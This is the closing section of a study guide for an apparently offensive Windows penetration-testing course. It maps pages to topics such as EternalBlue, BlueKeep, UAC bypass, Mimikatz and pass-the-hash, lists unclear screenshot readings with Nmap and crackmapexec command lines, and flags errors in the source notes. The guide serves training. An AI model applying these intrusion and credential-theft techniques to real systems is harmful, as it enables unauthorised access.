| 18 | psexec module run, EternalBlue theory | 3.12 to 3.13 |
| 19 | EternalBlue details, affected versions | 3.13 |
| 20-21 | AutoBlue, Nmap, vuln script, MSF exploit | 3.14 to 3.15 |
| 22-23 | RDP scan, rdp_scanner, Hydra, xfreerdp | 3.16 |
| 24-26 | BlueKeep theory, modules, targets | 3.17 |
| 27-29 | WinRM scan, crackmapexec, evil-winrm, winrm_login | 3.18 |
| 29-30 | Privilege escalation, Windows kernel | 3.19 |
| 31-33 | Suggesters, ms16_014, session 4 | 3.20 |
| 34-35 | Windows-Exploit-Suggester, MS16-135 | 3.20 to 3.21 |
| 36-37 | UAC, bypassing UAC, UACME, net users | 3.22 |
| 38-40 | HFS exploit, migration, access denied | 3.23 |
| 41-43 | UACME repo, msfvenom, Akagi64, migrate | 3.22 to 3.23 |
| 43-45 | Access tokens, privileges, incognito | 3.24 |
| 45-48 | HFS rescan, LOCAL SERVICE, impersonation | 3.24 |
| 49-52 | ADS theory and commands | 3.25 |
| 53-55 | SAM, LM, NTLM, hash diagrams | 3.26 |
| 56-59 | Unattended setup, unattend.xml, psexec | 3.27 |
| 60-63 | PowerUp, runas, hta_server, flag | 3.28 |
| 64-70 | Mimikatz, kiwi, SAM, LSA, logonpasswords | 3.29 |
| 71-72 | Pass-the-hash, crackmapexec, smbclient | 3.30 |

### [UNCLEAR] items

1. **Page 8:** the Nmap command line is not visible; the frame starts in
   the middle of the output. Best reading: `nmap -sV -sC 10.2.17.124`,
   because those scripts are in the default category. Uncertain.
2. **Page 12:** the module options table starts mid-table, so the first
   rows (including `RHOSTS` and `RPORT` defaults) are cut. Best reading:
   standard `iis_webdav_upload_asp` options. Uncertain.
3. **Page 18:** the psexec options table starts mid-table. Best reading:
   standard `exploit/windows/smb/psexec` options. Uncertain.
4. **Page 21:** the Nmap vulnerability script command line is not visible.
   Best reading: `nmap -p 445 --script smb-vuln-ms17-010 10.10.10.12`.
   Uncertain.
5. **Page 26:** the BlueKeep exploit output ends at `Lobbing eggs`. The
   session line is below the frame. Uncertain whether a session opened.
6. **Page 27:** the WinRM Nmap command line is not visible. Best reading:
   `nmap -sV -p 5985 10.2.18.45`. Uncertain.
7. **Page 43:** `migrate 688` succeeds, but PID 688 is not in the visible
   `ps` tail. Best reading: 688 is a SYSTEM process such as
   `winlogon.exe` or `services.exe`. Uncertain.
8. **Page 59:** the `unattend.xml` frame starts mid-file, so the earlier
   sections are not shown. The `AutoLogon` block is complete.
9. **Page 72:** the `crackmapexec ... -x "ipconfig"` output is not shown.
   Only the command line is visible.

### Items to double check

1. **WannaCry date.** The notes say June 27, 2017. Widely reported
   coverage places the outbreak on 12 May 2017. The guide keeps the course
   value and flags the conflict in 3.13.
2. **CVE number.** The theory slide says CVE-2017-0144; the Nmap script
   output says CVE-2017-0143. Both belong to MS17-010. Explained in 3.13.
3. **`Adminstrator` typo.** Page 59 shows a failed login with the
   misspelled username, then a successful one with the correct spelling.
   Kept as shown and explained in 3.27.
4. **`whoami /privs` typo.** Page 57 shows the invalid flag and the error,
   then the correct `/priv`. Kept as shown and explained in 3.27.
5. **`Service Info: OSs: Windows`.** Page 22 prints the plural `OSs`. Kept
   as printed; it is an Nmap formatting quirk, not a typo in the notes.
6. **Port 3333 service guess.** Page 22 shows `ssl/dec-notes?` for port
   3333. That is Nmap guessing wrong; the port is RDP. Explained in 3.16.
7. **`cadaver` with no arguments.** Page 10 shows `Terminated by signal
   2`, which is the instructor pressing Ctrl+C, not a tool error.
8. **AutoBlue commands.** The screenshots do not show the AutoBlue
   commands themselves. The workflow in 3.15 is marked ADDED CONTEXT and
   should be verified against the repository README.

### Coverage confirmation

Every page from 1 to 72 is mapped to a section above. Every tool,
command, flag, port, path, credential, hash, and flag value that appears
in the source is present in section 3 next to its theory. The only
repetition of commands outside section 3 is the Recap Card in section 7,
which is one-liners with section pointers. No command or tool is parked in
a separate tools or commands section.
